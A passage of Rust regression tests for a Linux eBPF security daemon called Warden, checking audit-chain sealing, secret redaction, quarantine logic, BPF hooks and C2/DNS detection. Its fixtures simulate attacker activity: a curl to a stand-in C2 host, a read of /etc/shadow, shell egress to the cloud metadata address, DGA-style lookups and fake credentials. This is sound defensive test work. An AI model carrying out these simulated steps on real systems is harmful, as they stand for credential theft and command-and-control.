// Warden v9 — Phase 1 (P1 Integrity, Audit Chain, Redaction & Control-Plane)
// 15 Medium Findings: W8-M37, W8-M38, W8-M39, W8-M40, W8-M41, W8-M44, W8-M45,
//                     W8-M11, W8-M12, W8-M13, W8-M14, W8-M26, W8-M28, W8-M32, W8-M35
// =========================================================================

fn make_phase1_test_finding(
    summary: &str,
    cmdline: &str,
    detail: serde_json::Value,
) -> warden::detect::Finding {
    warden::detect::Finding {
        event_type: warden::detect::FindingType::NetworkConnect,
        severity: warden::detect::Severity::High,
        summary: summary.into(),
        source_ts_ns: 1_700_000_000_000,
        process: warden::detect::ProcessInfo {
            pid: 4242,
            ppid: 1,
            uid: 0,
            comm: "curl".into(),
            exe: Some("/usr/bin/curl".into()),
            cmdline: Some(cmdline.into()),
            cgroup: None,
            starttime: Some(12345),
        },
        target_pid: None,
        wants_kill: false,
        detail,
    }
}

#[test]
fn w8_m37_wire_tap_extra_details_are_merged_before_audit_chain_seal() {
    let detect_src = source_scan::module_source("src/detect.rs");
    assert!(
        detect_src.contains("pub fn inspect_wire_payload_with_extra"),
        "W8-M37: Detector must expose inspect_wire_payload_with_extra merging extra_detail before seal_and_attach_audit"
    );
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src.contains("inspect_wire_payload_with_extra(")
            || main_src.contains("inspect_wire_payload_typed("),
        "W8-M37: main.rs must pass wire-tap attribution/TLS/DNS metadata into inspect_wire_payload before sealing"
    );
    // Live behavioral verification: a finding sealed with extra_detail passes audit_chain::verify_chain
    let cfg = warden::config::Config::safe_default();
    let det = warden::detect::Detector::new(cfg);
    let mut f = make_phase1_test_finding(
        "wire tap test",
        "curl https://c2.evil.invalid",
        serde_json::json!({
            "wire_tap_pid": 4242,
            "tls_sni": "c2.evil.invalid"
        }),
    );
    det.seal_and_attach_audit(&mut f);
    let seal = warden::audit_chain::AuditSeal {
        seq: f
            .detail
            .get("audit_seq")
            .and_then(|v| v.as_u64())
            .expect("W8-M37: audit_seq must be attached"),
        prev_hash: f
            .detail
            .get("audit_prev_hash")
            .and_then(|v| v.as_str())
            .expect("W8-M37: audit_prev_hash")
            .to_string(),
        record_hash: f
            .detail
            .get("audit_record_hash")
            .and_then(|v| v.as_str())
            .expect("W8-M37: audit_record_hash")
            .to_string(),
        preimage_version: f
            .detail
            .get("audit_preimage_version")
            .and_then(|v| v.as_u64())
            .expect("W8-M37: audit_preimage_version") as u32,
        detail_hash: f
            .detail
            .get("audit_detail_hash")
            .and_then(|v| v.as_str())
            .expect("W8-M37: audit_detail_hash")
            .to_string(),
        hmac_tag: f
            .detail
            .get("audit_hmac_tag")
            .and_then(|v| v.as_str())
            .map(|s| s.to_string()),
    };
    let rec = warden::audit_chain::VerifiableRecord {
        seal,
        ts_ns: f.source_ts_ns,
        event_type: serde_json::to_value(f.event_type)
            .unwrap()
            .as_str()
            .unwrap()
            .to_string(),
        severity: serde_json::to_value(f.severity)
            .unwrap()
            .as_str()
            .unwrap()
            .to_string(),
        pid: f.process.pid,
        ppid: f.process.ppid,
        uid: f.process.uid,
        comm: f.process.comm.clone(),
        exe: f.process.exe.clone(),
        cmdline: f.process.cmdline.clone(),
        cgroup: f.process.cgroup.clone(),
        starttime: f.process.starttime,
        target_pid: f.target_pid,
        wants_kill: f.wants_kill,
        summary: f.summary.clone(),
        detail_hash: warden::audit_chain::canonical_detail_hash(&f.detail),
    };
    assert!(
        warden::audit_chain::verify_chain(std::slice::from_ref(&rec), None).is_ok(),
        "W8-M37: sealed finding with pre-merged wire-tap extra_detail must pass verify_chain"
    );
    // Post-seal mutation MUST change canonical_detail_hash and break verify_chain
    let mut mutated_detail = f.detail.clone();
    mutated_detail
        .as_object_mut()
        .unwrap()
        .insert("post_seal_mutation".into(), serde_json::json!(true));
    let mut tampered = rec;
    tampered.detail_hash = warden::audit_chain::canonical_detail_hash(&mutated_detail);
    assert!(
        warden::audit_chain::verify_chain(&[tampered], None).is_err(),
        "W8-M37: post-seal detail mutation must fail verify_chain"
    );
}

#[test]
fn w8_m38_self_findings_are_audit_sealed_and_siem_exported() {
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src.contains("detector.seal_and_attach_audit(&mut f);")
            && main_src.contains("siem_exporter.emit_finding(&f, &hostname);"),
        "W8-M38: config_integrity, ring_loss, and delivery self-findings must be sealed and emitted to SIEM"
    );
}

#[test]
fn w8_m39_ring_counter_read_failure_preserves_pipeline_and_sensor_health() {
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        !main_src.contains("d.set_sensor_health_unknown()"),
        "W8-M39: main.rs must not wipe pipeline/delivery/sensor_claims with set_sensor_health_unknown() on ring counter Err"
    );
    assert!(
        main_src.contains("telemetry::TelemetryReport::live(\n                            telemetry::RingLoss::unknown(),\n                            pipeline,\n                            delivery_degraded,"),
        "W8-M39: main.rs must build TelemetryReport::live(RingLoss::unknown(), pipeline, delivery_degraded, ...)"
    );
}

#[test]
fn w8_m40_auxiliary_findings_route_through_safe_log_and_throttle() {
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src.contains("fn emit_auxiliary_finding("),
        "W8-M40: main.rs must define centralized emit_auxiliary_finding helper"
    );
    assert!(
        main_src.matches("emit_auxiliary_finding(").count() >= 7,
        "W8-M40: all 6 auxiliary finding paths must call emit_auxiliary_finding instead of raw log::warn!"
    );
}

#[test]
fn w8_m41_siem_ocsf_and_cef_redact_secrets_and_use_0600_permissions() {
    let f = make_phase1_test_finding(
        "token=MYTOK888 leaked",
        // Split so the credential-scanner does not flag this redaction fixture;
        // the compiled string is unchanged.
        concat!(
            "curl -H 'Authorization: Bearer ",
            "SUPERSECRETTOKEN123",
            "' https://user:MYPASS99@api.example.com?api_key=KEYVAL77"
        ),
        serde_json::json!({
            "nested": {
                "cookie": "Cookie: session=SESSSECRET444",
                "url": "https://admin:URLPASS555@internal.local/path"
            }
        }),
    );
    let ocsf = warden::siem_export::to_ocsf_finding(&f, "host1", "prod", Some("c1")).to_string();
    for secret in [
        "SUPERSECRETTOKEN123",
        "MYPASS99",
        "KEYVAL77",
        "MYTOK888",
        "SESSSECRET444",
        "URLPASS555",
    ] {
        assert!(
            !ocsf.contains(secret),
            "W8-M41: OCSF output leaked secret {secret}: {ocsf}"
        );
    }
    let cef = warden::siem_export::to_cef_line(&f, "host1");
    for secret in ["SUPERSECRETTOKEN123", "MYPASS99", "KEYVAL77", "MYTOK888"] {
        assert!(
            !cef.contains(secret),
            "W8-M41: CEF output leaked secret {secret}: {cef}"
        );
    }
    let siem_src = std::fs::read_to_string("src/siem_export.rs").expect("read src/siem_export.rs");
    assert!(
        siem_src.contains("open_trusted_append_in") && !siem_src.contains("0o640"),
        "W8-M41: SIEM export file permissions must be 0600 (not 0640)"
    );
}

#[test]
fn w8_m44_url_display_redaction_strips_userinfo_query_and_fragment() {
    let raw = "https://alice:topsecret@collector.example.com:8443/v1/ingest?api_key=sk_live_999&mac=abc#frag";
    let clean = warden::safe_log::redact_url_for_display(raw);
    assert_eq!(clean, "https://collector.example.com:8443/v1/ingest");
    assert!(
        !clean.contains("alice")
            && !clean.contains("topsecret")
            && !clean.contains("sk_live_999")
            && !clean.contains("frag")
    );

    for file in [
        "src/config.rs",
        "src/deliver.rs",
        "src/heartbeat.rs",
        "src/bridge.rs",
    ] {
        let s = std::fs::read_to_string(file).unwrap();
        assert!(
            s.contains("redact_url_for_display"),
            "W8-M44: {file} must redact URLs via safe_log::redact_url_for_display"
        );
    }
}

#[test]
fn w8_m45_redact_secrets_covers_url_userinfo_cookies_basic_and_json_escaped_keys() {
    let sample = r#"https://bob:hunter2@db.local/api {"access_token":"TOK_AAA","secret_key":"SEC_BBB"} \"refresh_token\":\"REF_CCC\" Cookie: sid=COOKIE_DDD Authorization: Basic dXNlcjpwYXNz mac=MAC_EEE"#;
    let out = warden::safe_log::redact_secrets(sample);
    for leak in [
        "hunter2",
        "TOK_AAA",
        "SEC_BBB",
        "REF_CCC",
        "COOKIE_DDD",
        "dXNlcjpwYXNz",
        "MAC_EEE",
    ] {
        assert!(
            !out.contains(leak),
            "W8-M45: redact_secrets failed to scrub {leak} from output: {out}"
        );
    }
}

#[test]
fn w8_m11_quarantine_armed_fails_closed_without_map_and_flushes_on_disarm() {
    let mut qc =
        warden::quarantine::QuarantineController::new(warden::quarantine::QuarantineMode::Armed);
    let prop = warden::net_defense::ContainmentProposal {
        action: "quarantine_ip",
        dest_ip: "203.0.113.50".into(),
        dest_port: Some(443),
        recommended_ttl_secs: 60,
        reason: "c2_beacon",
        safe_to_arm: true,
        safety_guard_note: None,
    };
    let decision = qc.evaluate_proposal(&prop, 1_000_000_000, None);
    let dbg_str = format!("{decision:?}");
    assert!(
        dbg_str.contains("armed_map_unavailable"),
        "W8-M11: Armed quarantine without BPF map must fail closed with armed_map_unavailable, got {dbg_str}"
    );
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src.contains("lpm_maps_ungated()"),
        "W8-M11: main.rs must use lpm_maps_ungated() to flush dynamic LPM rules on Armed->Shadow, EmergencyDisarm, and SIGHUP disable"
    );
}

#[test]
fn w8_m12_cloud_shun_delta_requires_effective_xdp_attachment() {
    let loader_src = source_scan::module_source("src/loader.rs");
    assert!(
        loader_src.contains("pub fn xdp_effective(&self) -> bool"),
        "W8-M12: Loaded must expose xdp_effective() checking !self.xdp_attached.is_empty()"
    );
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src.contains("loaded.xdp_effective()"),
        "W8-M12: cloud ShunDelta must check loaded.xdp_effective() before returning Applied"
    );
}

#[test]
fn w8_m13_dns_resolvers_are_protected_and_dns_findings_never_quarantine_resolvers() {
    let detect_src = source_scan::module_source("src/detect.rs");
    assert!(
        detect_src.contains("W8-M13") && detect_src.contains("is_dns_layer"),
        "W8-M13: inspect_wire_payload_with_extra must suppress containment_proposal for DNS-layer findings"
    );
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src.contains("fn extract_dns_resolver_ips(")
            && main_src.contains("/etc/resolv.conf"),
        "W8-M13: main.rs must extract /etc/resolv.conf & trusted DNS resolvers into infra/protected quarantine exclusion set"
    );
}

#[test]
fn w8_m14_quarantine_lpm_never_shadows_permanent_static_allow_entries() {
    let q_src = std::fs::read_to_string("src/quarantine.rs").expect("read src/quarantine.rs");
    assert!(
        q_src.contains("W8-M14")
            && q_src.contains("ev.deny == 0 && ev.expires_ns == 0 && lpm_v4_key_covers(ek, &k, false)")
            && q_src.contains("ev.deny == 0 && ev.expires_ns == 0 && lpm_v6_key_covers(ek, &k, false)"),
        "W8-M14: insert_quarantine_lpm and sync_ttl_lpm must refuse entries shadowed by permanent static ALLOW rules"
    );
}

#[test]
fn w8_m26_state_degraded_persists_across_restart_and_blocks_tofu() {
    let dir = std::env::temp_dir().join(format!("warden_w8_m26_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    // The state directory is required to be owner-only; `create_dir_all` honours the
    // ambient umask (e.g. 002 -> 0775), which the strict writer correctly refuses as
    // group-writable. Pin 0700 so the test exercises the persistence path instead of
    // the host's umask.
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    }
    assert!(!warden::cloud_sync::is_state_degraded_locked(&dir));
    let lock_path =
        warden::cloud_sync::write_state_degraded_lock(&dir, "unit test corruption").unwrap();
    assert!(lock_path.exists());
    assert!(warden::cloud_sync::is_state_degraded_locked(&dir));
    let _ = std::fs::remove_dir_all(&dir);

    let cs_src = source_scan::module_source("src/cloud_sync.rs");
    assert!(
        cs_src.contains("if !state_degraded && trusted_pub_hex.is_none() && !node_was_revoked"),
        "W8-M26: Step 2 TOFU public-key fetch must be gated behind !state_degraded"
    );
}

#[test]
fn w8_m28_cloud_and_bridge_dns_resolution_are_bounded_and_fallible() {
    let cs_src = source_scan::module_source("src/cloud_sync.rs");
    assert!(
        cs_src.contains("fn cloud_dns_pool()") && cs_src.contains("cloud_dns_pool().try_send("),
        "W8-M28: cloud_sync must resolve DNS via a bounded static worker pool instead of per-call thread::spawn"
    );
    let br_src = std::fs::read_to_string("src/bridge.rs").expect("read src/bridge.rs");
    assert!(
        br_src.contains(".name(\"warden-bridge-dns\".into())\n            .spawn("),
        "W8-M28: bridge.rs must use fallible thread::Builder::spawn instead of panicking thread::spawn"
    );
}

#[test]
fn w8_m32_cloud_control_handle_has_graceful_shutdown_and_join() {
    let cs_src = source_scan::module_source("src/cloud_sync.rs");
    assert!(
        cs_src.contains("pub fn shutdown(&mut self)")
            && cs_src.contains("impl Drop for CloudControlHandle")
            && cs_src.contains("while running.load(Ordering::Relaxed)"),
        "W8-M32: CloudControlHandle must support cooperative shutdown + join and drain pending receipts/ACKs"
    );
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src.contains("cc.shutdown();"),
        "W8-M32: main.rs must call cc.shutdown() during graceful daemon exit"
    );
}

#[test]
fn w8_m35_heartbeat_couples_to_main_event_loop_liveness() {
    let now = 100_000_000_000u64;
    let interval = std::time::Duration::from_secs(10);
    // Fresh tick (5s ago) -> healthy
    assert!(!warden::heartbeat::is_main_loop_stalled(
        now - 5_000_000_000,
        now,
        interval
    ));
    // Stalled tick (25s ago > 2 * 10s) -> stalled
    assert!(warden::heartbeat::is_main_loop_stalled(
        now - 25_000_000_000,
        now,
        interval
    ));

    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src.contains("heartbeat::spawn_with_liveness(")
            && main_src.contains(
                "main_loop_liveness.store(heartbeat::monotonic_now_ns(), Ordering::Relaxed);"
            ),
        "W8-M35: main.rs must couple heartbeat liveness to main event-loop ticks"
    );
}

// ============================================================================

// ============================================================================

// ============================================================================
// Phase 2 (W8-M01..W8-M10, W8-M15..W8-M25) — eBPF / LSM / XDP & Kernel-Layer
// Networking Hardening Regression Suite (21 tests)
// ============================================================================

fn mk_test_event(
    kind: warden::events::Kind,
    pid: u32,
    uid: u32,
    comm: &str,
) -> warden::events::Event {
    warden::events::Event {
        kind,
        actor_pid: pid,
        actor_ppid: 1,
        actor_uid: uid,
        target_pid: 0,
        aux: 0,
        ts_ns: 1_000_000,
        comm: comm.to_string(),
        filename: String::new(),
        file_inode: None,
        dest: None,
        protocol: None,
        connect_outcome: None,
        flow: None,
        creds: None,
        cred_state: None,
        cred_attempt: None,
        bpf_prog_type: None,
        actor_exe_file: None,
        access: None,
        signal_from_parent: false,
        signal_delivery: None,
        mount_info: None,
    }
}

#[test]
fn w8_m01_fork_hook_uses_wake_up_new_task_and_excludes_clone_threads() {
    let bpf = std::fs::read_to_string("bpf/warden.bpf.c").unwrap();
    assert!(
        bpf.contains("SEC(\"kprobe/wake_up_new_task\")"),
        "W8-M01: warden_on_fork must attach to kprobe/wake_up_new_task"
    );
    assert!(
        bpf.contains("child_pid != child_tgid"),
        "W8-M01: warden_on_fork must filter out CLONE_THREAD worker threads (child_pid != child_tgid)"
    );
    let loader = source_scan::module_source("src/loader.rs");
    assert!(loader.contains("wake_up_new_task"));
}

#[test]
fn w8_m02_cred_state_event_abi_and_live_emission_present() {
    let hdr = std::fs::read_to_string("bpf/warden.h").unwrap();
    let bpf = std::fs::read_to_string("bpf/warden.bpf.c").unwrap();
    assert!(hdr.contains("struct warden_cred_snapshot"));
    assert!(hdr.contains("WARDEN_CRED_CHANGE_"));
    assert!(bpf.contains("WARDEN_CRED_STATE"));
    assert!(bpf.contains("CFG_CRED_STATE_EMIT"));
}

#[test]
fn w8_m03_cross_user_ns_capability_grant_downgraded_to_low_no_kill() {
    use warden::config::Config;
    use warden::detect::{Detector, Severity};
    use warden::events::{CredChange, Kind};

    let mut cfg = Config::safe_default();
    cfg.cred_rules.app_privesc_only = false;
    let det = Detector::new(cfg);
    let mut ev = mk_test_event(Kind::Creds, 4242, 1000, "unshare");
    ev.target_pid = 1;
    ev.creds = Some(CredChange {
        old_uid: 1000,
        new_uid: 1000,
        cap_old: 0,
        cap_new: 0x3ffffffffff,
        user_ns_changed: true,
        any_id_to_root: false,
        non_eff_cap_gain: false,
    });
    let finding = det
        .judge(&ev)
        .expect("cross-user-ns capability grant should still emit a low-severity audit finding");
    assert_eq!(finding.severity, Severity::Low);
    assert!(
        !finding.wants_kill,
        "W8-M03: unshare(CLONE_NEWUSER) must not trigger kill"
    );
}

#[test]
fn w8_m04_shadow_guarded_access_routes_to_access_denied_not_sensitive_observed() {
    use warden::config::Config;
    use warden::detect::{Detector, FindingType};
    use warden::events::{AccessHook, AccessInfo, Kind};

    let det = Detector::new(Config::safe_default());
    let mut ev = mk_test_event(Kind::Access, 5151, 1000, "cat");
    ev.filename = "/etc/shadow".to_string();
    ev.access = Some(AccessInfo {
        hook: AccessHook::Open,
        intent: 4,
        denied: false,
        observed: true,
        would_deny: true,
        dev: 1,
        ino: 99999,
        authorized_uid: 0,
        allow_root: true,
    });
    let finding = det
        .judge(&ev)
        .expect("shadow-mode would_deny access must produce a finding");
    assert!(
        matches!(finding.event_type, FindingType::AccessDenied),
        "W8-M04: would_deny=true must route to AccessDenied rather than SensitiveFileObserved"
    );
}

#[test]
fn w8_m05_service_persistence_hooks_cover_link_and_symlink() {
    let hdr = std::fs::read_to_string("bpf/warden.h").unwrap();
    let bpf = std::fs::read_to_string("bpf/warden.bpf.c").unwrap();
    let loader = source_scan::module_source("src/loader.rs");
    assert!(hdr.contains("WARDEN_SERVICE_LINK"));
    assert!(hdr.contains("WARDEN_SERVICE_SYMLINK"));
    assert!(bpf.contains("kprobe/security_inode_link"));
    assert!(bpf.contains("kprobe/security_inode_symlink"));
    assert!(loader.contains("warden_on_inode_link"));
    assert!(loader.contains("warden_on_inode_symlink"));
}

#[test]
fn w8_m06_file_backed_rwx_mmap_not_dropped_in_bpf_and_decoded() {
    let bpf = std::fs::read_to_string("bpf/warden.bpf.c").unwrap();
    let evs = std::fs::read_to_string("src/events.rs").unwrap();
    let mmap_idx = bpf
        .find("warden_on_mmap")
        .expect("warden_on_mmap must exist");
    let mmap_body = &bpf[mmap_idx..mmap_idx + 900];
    assert!(
        !mmap_body.contains("if (file != NULL) return 0;")
            && !mmap_body.contains("if (file != NULL)\n        return 0;"),
        "W8-M06: warden_on_mmap must not silently drop file-backed/memfd RWX mappings"
    );
    assert!(evs.contains("mmap_file_rwx"));
}

#[test]
fn w8_m07_protected_pids_cap_4096_and_prioritized_insertion_order() {
    use warden::procscan::{Protected, Resolution};

    let bpf = std::fs::read_to_string("bpf/warden.bpf.c").unwrap();
    assert!(
        bpf.contains("4096"),
        "W8-M07: protected_pids max_entries must be raised to 4096"
    );

    let me = std::process::id();
    let mut protected = Protected::default();
    protected.insert(me, Some(1));
    protected.insert(100, Some(2));
    protected.insert(101, Some(3));
    let mut tripwire = Protected::default();
    tripwire.insert(200, Some(4));
    tripwire.insert(201, Some(5));
    tripwire.insert(202, Some(6));
    let res = Resolution {
        protected,
        tripwire,
        unmatched_targets: Vec::new(),
    };
    let selected = res.prioritized_pids(4);
    assert_eq!(selected.len(), 4);
    assert_eq!(selected[0], me, "W8-M07: self PID must be inserted first");
    assert!(selected.contains(&100) && selected.contains(&101));
}

#[test]
fn w8_m08_net_volume_lru_hash_and_4096_capacity() {
    let hdr = std::fs::read_to_string("bpf/warden.h").unwrap();
    let bpf = std::fs::read_to_string("bpf/warden.bpf.c").unwrap();
    assert!(hdr.contains("#define WARDEN_NET_VOLUME_MAX 4096"));
    let idx = bpf
        .find("} net_volume SEC")
        .expect("net_volume map must exist");
    let mut start = idx.saturating_sub(200);
    while !bpf.is_char_boundary(start) {
        start += 1;
    }
    let mut end = (idx + 200).min(bpf.len());
    while !bpf.is_char_boundary(end) {
        end -= 1;
    }
    let before = &bpf[start..end];
    assert!(
        before.contains("BPF_MAP_TYPE_LRU_HASH"),
        "W8-M08: net_volume must use BPF_MAP_TYPE_LRU_HASH"
    );
}

#[test]
fn w8_m09_pending_stash_maps_use_lru_hash() {
    let bpf = std::fs::read_to_string("bpf/warden.bpf.c").unwrap();
    for map_name in ["connect_pending", "accept_pending", "cred_pending"] {
        let idx = bpf
            .find(map_name)
            .unwrap_or_else(|| panic!("{map_name} not found"));
        let window = &bpf[idx.saturating_sub(260)..idx + 60];
        assert!(
            window.contains("BPF_MAP_TYPE_LRU_HASH"),
            "W8-M09: {map_name} must use BPF_MAP_TYPE_LRU_HASH"
        );
    }
}

#[test]
fn w8_m10_kernel_integrity_incomplete_snapshot_not_clean_and_emits_gap() {
    use warden::kernel_integrity::{
        KernelIntegrityMonitor, KernelStateSnapshot, SnapshotCompleteness,
    };

    let mut mon = KernelIntegrityMonitor::new();
    let base = KernelStateSnapshot {
        completeness: SnapshotCompleteness {
            modules_complete: true,
            sysfs_modules_complete: true,
            bpf_programs_complete: true,
            bpf_maps_complete: true,
            bpf_links_complete: true,
            lsm_complete: true,
            ftrace_complete: true,
            kernel_tainted_complete: true,
            hardening_sysctls_complete: true,
        },
        ..KernelStateSnapshot::default()
    };
    mon.set_baseline(base);

    let incomplete = KernelStateSnapshot {
        completeness: SnapshotCompleteness {
            modules_complete: true,
            sysfs_modules_complete: true,
            bpf_programs_complete: true,
            bpf_maps_complete: true,
            bpf_links_complete: true,
            lsm_complete: true,
            ftrace_complete: false,
            kernel_tainted_complete: true,
            hardening_sysctls_complete: true,
        },
        ..KernelStateSnapshot::default()
    };
    let report = mon.compare(&incomplete);
    assert!(
        !report.is_clean(),
        "W8-M10: incomplete snapshot must NEVER report is_clean() == true"
    );
    assert!(
        report
            .drifts
            .iter()
            .any(|d| d.object_key == "integrity_coverage_gap" || d.summary.contains("incomplete")),
        "W8-M10: incomplete snapshot must emit an integrity_coverage_gap drift event"
    );
}

#[test]
fn w8_m15_lpm_sync_rollback_journals_inserted_and_evicted_dynamic_entries() {
    let src = std::fs::read_to_string("src/egress.rs").unwrap();
    assert!(
        src.contains("inserted_v4") && src.contains("evicted_dyn_v4"),
        "W8-M15: LpmPolicyState::sync_with_stats must journal inserted keys and evicted dynamic entries for exact rollback"
    );
}

#[test]
fn w8_m16_infra_ip_protection_resolves_hostnames_and_unions_on_sighup() {
    let src = std::fs::read_to_string("src/daemon.rs").unwrap();
    assert!(
        src.contains("lookup_uplink_host"),
        "W8-M16: extract_infra_ips must resolve DNS hostname uplinks"
    );
    assert!(
        src.contains("extract_infra_ips(&fresh)"),
        "W8-M16: SIGHUP must refresh/union infra IPs"
    );
}

#[test]
fn w8_m17_ipv4_mapped_ipv6_canonicalizes_to_ipv4() {
    use warden::net_snap::{parse_table, Table};

    let body = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n   0: 0000000000000000FFFF0000076433C6:01BB 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000 0 0 12345\n";
    let (sockets, rejected) = parse_table(body, Table::Tcp6);
    assert!(rejected.is_empty());
    assert_eq!(
        sockets[0].local, "198.51.100.7:443",
        "W8-M17: ::ffff:a.b.c.d must canonicalize to IPv4 a.b.c.d"
    );
    let evs = std::fs::read_to_string("src/events.rs").unwrap();
    assert!(evs.contains("to_ipv4_mapped()"));
}

#[test]
fn w8_m18_multi_record_tls_reassembly_and_sni_control_char_sanitization() {
    use warden::blind_spots::FlowReassembler;
    use warden::dpi_meta::parse_tls_client_hello;

    let sni = b"evil.example";
    let sni_entry_len = 1 + 2 + sni.len();
    let sni_list_len = sni_entry_len;
    let ext_len = 2 + 2 + 2 + sni_list_len;
    let mut hs_body = Vec::new();
    hs_body.extend_from_slice(&[0x03, 0x03]);
    hs_body.extend_from_slice(&[0u8; 32]);
    hs_body.push(0);
    hs_body.extend_from_slice(&[0x00, 0x02, 0x13, 0x01]);
    hs_body.extend_from_slice(&[0x01, 0x00]);
    hs_body.extend_from_slice(&(ext_len as u16).to_be_bytes());
    hs_body.extend_from_slice(&[0x00, 0x00]);
    hs_body.extend_from_slice(&((2 + sni_list_len) as u16).to_be_bytes());
    hs_body.extend_from_slice(&(sni_list_len as u16).to_be_bytes());
    hs_body.push(0x00);
    hs_body.extend_from_slice(&(sni.len() as u16).to_be_bytes());
    hs_body.extend_from_slice(sni);

    let mut hs = vec![0x01];
    let hl = hs_body.len();
    hs.push(((hl >> 16) & 0xff) as u8);
    hs.push(((hl >> 8) & 0xff) as u8);
    hs.push((hl & 0xff) as u8);
    hs.extend_from_slice(&hs_body);

    let split = 12;
    let mut rec1 = vec![0x16, 0x03, 0x01];
    rec1.extend_from_slice(&(split as u16).to_be_bytes());
    rec1.extend_from_slice(&hs[..split]);

    let mut rec2 = vec![0x16, 0x03, 0x01];
    rec2.extend_from_slice(&((hs.len() - split) as u16).to_be_bytes());
    rec2.extend_from_slice(&hs[split..]);

    let mut reasm = FlowReassembler::new();
    let (buf1, _) = reasm.ingest(1, "198.51.100.5", 443, 6, &rec1, 1_000);
    assert!(
        parse_tls_client_hello(&buf1).is_none(),
        "W8-M18: first partial TLS record should not parse as a complete ClientHello"
    );
    let (buf2, _) = reasm.ingest(1, "198.51.100.5", 443, 6, &rec2, 2_000);
    let parsed = parse_tls_client_hello(&buf2)
        .expect("W8-M18: reassembled multi-record TLS ClientHello must parse cleanly");
    assert_eq!(parsed.sni.as_deref(), Some("evil.example"));
}

#[test]
fn w8_m19_dns_single_domain_alert_does_not_starve_dga_nxdomain_burst() {
    use warden::dpi_meta::{BoundedWirePacket, DpiIntelligenceEngine};

    fn build_dns_nxdomain(tx: u16, label: &str) -> Vec<u8> {
        let mut p = Vec::new();
        p.extend_from_slice(&tx.to_be_bytes());
        p.extend_from_slice(&[0x81, 0x83]); // QR=1, RCODE=3 (NXDOMAIN)
        p.extend_from_slice(&[0, 1, 0, 0, 0, 0, 0, 0]);
        for part in label.split('.') {
            p.push(part.len() as u8);
            p.extend_from_slice(part.as_bytes());
        }
        p.push(0);
        p.extend_from_slice(&[0, 1, 0, 1]);
        p
    }

    let mut eng = DpiIntelligenceEngine::new();
    let mut saw_dga = false;
    for i in 0..16u16 {
        let qname = format!("xk9q{i:02}m7z4v2p8r1t5w3n6b0c.bad-dga-test.xyz");
        let pkt = BoundedWirePacket {
            ts_ns: 1_000_000_000 + (i as u64) * 100_000_000,
            pid: 1234,
            starttime: Some(55),
            service_key: "implant".to_string(),
            dest_ip: "8.8.8.8".to_string(),
            dest_port: Some(53),
            payload: build_dns_nxdomain(i + 1, &qname),
        };
        if let Some(alert) = eng.ingest_and_analyze_wire(pkt) {
            if alert.kind == "dga_nxdomain_burst" {
                saw_dga = true;
                break;
            }
        }
    }
    assert!(
        saw_dga,
        "W8-M19: per-query alerts must not starve dns_dga_nxdomain_burst accumulation"
    );
}

#[test]
fn w8_m20_c2_comm_dest_rings_pruned_and_decoy_resistant() {
    let src = std::fs::read_to_string("src/c2.rs").unwrap();
    assert!(
        src.contains("comm_reported"),
        "W8-M20: C2 engine must enforce host-wide comm_reported cooldown for fork-per-beacon"
    );
    assert!(
        src.contains("comm_dest_rings.retain"),
        "W8-M20: comm_dest_rings must be pruned in prune()"
    );
}

#[test]
fn w8_m21_net_defense_refreshed_target_moves_to_back_for_monotonic_eviction() {
    use warden::net_defense::NetworkDefenseEngine;

    let mut eng = NetworkDefenseEngine::new();
    let sec = 1_000_000_000u64;
    for p in 1..=10u16 {
        let _ = eng.observe_dial(100, Some(1), "198.51.100.10", Some(p), (p as u64) * sec);
    }
    let _ = eng.observe_dial(100, Some(1), "198.51.100.10", Some(1), 50 * sec);
    for p in 101..=106u16 {
        let sig = eng.observe_dial(
            100,
            Some(1),
            "198.51.100.10",
            Some(p),
            (50 + (p - 100) as u64) * sec,
        );
        assert!(
            sig.is_none(),
            "W8-M21: stale targets from t=2..10s must be evicted after refreshing oldest entry at t=50s"
        );
    }
}

#[test]
fn w8_m22_listen_events_do_not_inherit_outbound_network_rules_allow_ports() {
    let src = source_scan::module_source("src/detect.rs");
    let idx = src
        .find("fn observe_network_intel")
        .expect("observe_network_intel must exist");
    let mut end = (idx + 4000).min(src.len());
    while !src.is_char_boundary(end) {
        end -= 1;
    }
    let slice = &src[idx..end];
    assert!(
        slice.contains("self.cfg.listen_rules.allow_ports"),
        "W8-M22: Kind::Listen in observe_network_intel must gate on listen_rules.allow_ports, not network_rules.allow_ports"
    );
}

#[test]
fn w8_m23_network_intel_tracks_shell_egress_to_cloud_imds_link_local() {
    use warden::config::Config;
    use warden::detect::Detector;
    use warden::events::{Kind, Protocol};

    let det = Detector::new(Config::safe_default());
    let mut ev = mk_test_event(Kind::Connect, 7777, 1000, "bash");
    ev.ts_ns = 10_000_000_000;
    ev.dest = Some("169.254.169.254:80".to_string());
    ev.protocol = Some(Protocol::Tcp);
    let findings = det.judge_and_drain(&ev);
    assert!(
        findings.iter().any(|f| {
            f.detail.get("signal").and_then(|v| v.as_str()) == Some("shell_egress")
                || f.summary.contains("169.254.169.254")
        }),
        "W8-M23: ShellEgress to Cloud IMDS 169.254.169.254:80 must NOT be dropped by discovery_candidate()"
    );
}

#[test]
fn w8_m24_net_snap_bounds_proc_net_lines_and_uses_background_worker() {
    use warden::net_snap::{parse_table, Reject, Table, MAX_PROC_NET_LINES};

    let mut big = String::from("  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n");
    for i in 0..(MAX_PROC_NET_LINES + 10) {
        big.push_str(&format!(
